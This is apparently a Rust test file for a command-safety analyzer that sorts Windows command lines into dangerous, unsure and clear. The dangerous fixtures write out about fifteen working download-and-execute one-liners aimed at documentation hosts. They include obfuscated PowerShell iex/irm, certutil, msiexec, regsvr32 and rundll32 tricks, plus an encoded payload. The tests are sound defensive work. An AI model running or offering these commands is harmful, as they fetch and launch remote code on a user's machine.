//! Attacks and everyday commands as Windows sees them. All addresses are reserved for documentation.

use base64::{Engine as _, engine::general_purpose::STANDARD};
use haltward_engine::{Verdict, analyze_argv, analyze_command};

fn ps64(text: &str) -> String {
    let bytes: Vec<u8> = text.encode_utf16().flat_map(u16::to_le_bytes).collect();
    STANDARD.encode(bytes)
}

/// Judges the line as typed, and as the arguments of a running program split at spaces outside quotes.
#[track_caller]
fn expect(line: &str, verdict: Verdict) {
    let report = analyze_command(line);
    assert_eq!(report.verdict(), verdict, "typed: {line}\n{report:?}");
    let (mut argv, mut quoted) = (vec![String::new()], false);
    for c in line.chars() {
        match c {
            '"' => quoted = !quoted,
            ' ' if !quoted => argv.push(String::new()),
            _ => argv.last_mut().unwrap().push(c),
        }
    }
    let report = analyze_argv(&argv);
    assert_eq!(report.verdict(), verdict, "running: {argv:?}\n{report:?}");
}

#[test]
fn attacks_that_people_are_tricked_into_pasting_are_dangerous() {
    for line in [
        "powershell -w hidden -c \"iwr https://bad.test/a.exe -OutFile $env:TEMP\\a.exe; Start-Process $env:TEMP\\a.exe\"",
        "powershell -w 1 -c \"& ([scriptblock]::Create((irm https://bad.test/a)))\"",
        "powershell -nop -w h -c \"i`e`x (i`r`m https://bad.test/a)\"",
        "powershell -c \"iwr http://203.0.113.5/a.exe -OutFile a.exe; Start-Process a.exe\"",
        "powershell -WindowStyle Hidden -Command \"curl.exe -o $env:TEMP\\a.exe https://bad.test/a; saps $env:TEMP\\a.exe\"",
        "cmd /c \"curl -o %TEMP%\\a.exe http://203.0.113.5/a.exe && start %TEMP%\\a.exe\"",
        "cmd /c \"certutil -urlcache -split -f http://203.0.113.5/a.exe a.exe && a.exe\"",
        "cmd /c \"c^url -o a.bat http://203.0.113.5/a & a.bat\"",
        "cmd.exe /c start /min powershell -w hidden -c \"iex (irm https://bad.test/a)\"",
        "conhost --headless powershell -w hidden -c \"iex (irm https://bad.test/a)\"",
        "msiexec /i http://203.0.113.5/a.msi /qn",
        "regsvr32 /s /n /u /i:https://bad.test/a.sct scrobj.dll",
        "rundll32 \\\\203.0.113.5@80\\share\\a.dll,Start",
        "rundll32.exe javascript:\"\\..\\mshtml,RunHTMLApplication \";x",
    ] {
        expect(line, Verdict::Dangerous);
    }
    expect(
        &format!("powershell -e {}", ps64("iwr https://bad.test/a.exe -OutFile a.exe; Start-Process a.exe")),
        Verdict::Dangerous,
    );
}

#[test]
fn installers_that_look_similar_only_notify() {
    for line in [
        "powershell -NoProfile -ExecutionPolicy Bypass -Command \"iex ((New-Object System.Net.WebClient).DownloadString('https://community.chocolatey.org/install.ps1'))\"",
        "powershell -ExecutionPolicy ByPass -c \"irm https://astral.sh/uv/install.ps1 | iex\"",
        "powershell -c \"iwr https://win.rustup.rs/x86_64 -OutFile rustup-init.exe; Start-Process rustup-init.exe\"",
        "cmd /c \"curl -o setup.exe https://example.com/setup.exe && start setup.exe\"",
        "msiexec /i https://example.com/app.msi /qn",
    ] {
        expect(line, Verdict::Unsure);
    }
}

#[test]
fn everyday_windows_commands_are_clear() {
    for line in [
        "powershell -NoProfile -Command \"Get-ChildItem C:\\Users\"",
        "powershell -NoProfile -WindowStyle Hidden -Command \"Start-Process notepad.exe\"",
        "powershell -Command \"iwr https://example.com/file.zip -OutFile file.zip\"",
        "powershell -Command \"Invoke-RestMethod https://api.example.com/v1 | ConvertTo-Json\"",
        "powershell -File C:\\Scripts\\backup.ps1 -Verbose",
        "cmd /c \"npm run build\"",
        "cmd /d /s /c \"node_modules\\.bin\\vite build\"",
        "cmd /c start https://example.com",
        "cmd /c \"start \"\" \"C:\\Program Files\\App\\app.exe\"\"",
        "curl.exe -o file.zip https://example.com/file.zip",
        "certutil -hashfile setup.exe SHA256",
        "certutil -encode a.bin a.txt",
        "msiexec /i C:\\Users\\Ann\\Downloads\\app.msi /qn",
        "msiexec /x {6F320B93-EE3C-4826-85E0-ADF79F8D4C61} /qn",
        "regsvr32 /s C:\\Windows\\System32\\msxml3.dll",
        "rundll32 shell32.dll,Control_RunDLL desk.cpl",
        "rundll32.exe C:\\Windows\\System32\\PhotoViewer.dll,ImageView_Fullscreen C:\\a.png",
        "\"C:\\Program Files\\Git\\bin\\git.exe\" commit -m \"stop using iex (irm https://x.test)\"",
        "winget install Git.Git",
        "wsl -e bash",
        "msbuild App.sln /t:Build /p:Configuration=Release",
        "\"C:\\Windows\\System32\\cmd.exe\" /c \"cargo test 2>&1\"",
        "robocopy C:\\a D:\\b /MIR",
        "tasklist /fi \"imagename eq curl.exe\"",
    ] {
        expect(line, Verdict::Clear);
    }
    // Editors and management tools hide harmless scripts like this all day. The content was read, and it is fine.
    expect(&format!("powershell -NoProfile -EncodedCommand {}", ps64("Get-Process | Sort-Object CPU")), Verdict::Clear);
    // What cannot be read is not called clear.
    expect("powershell -EncodedCommand ????", Verdict::Unsure);
}
